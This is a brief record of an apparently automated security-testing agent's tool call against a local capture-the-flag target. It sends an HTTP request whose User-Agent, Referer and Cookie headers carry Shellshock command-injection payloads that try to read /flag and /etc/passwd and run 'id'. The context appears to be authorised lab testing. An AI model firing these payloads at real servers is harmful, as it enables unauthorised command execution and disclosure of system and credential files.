# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, shellshock on root path - expect 401/500 with no command execution","directly_call_identifier":"shellshock_root_path_test","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"User-Agent: () { :; }; /bin/cat /flag\nReferer: () { :; }; /bin/cat /etc/passwd\nCookie: () { :; }; id","https":"auto","method":"GET","redirect-times":0,"show-request":"yes","timeout":5,"url":"http://127.0.0.1:32829/"},"next_movements":[{"id":"range_nullbyte_test","op":"done"},{"id":"shellshock_mod_cgi_test","op":"doing"}]}
```

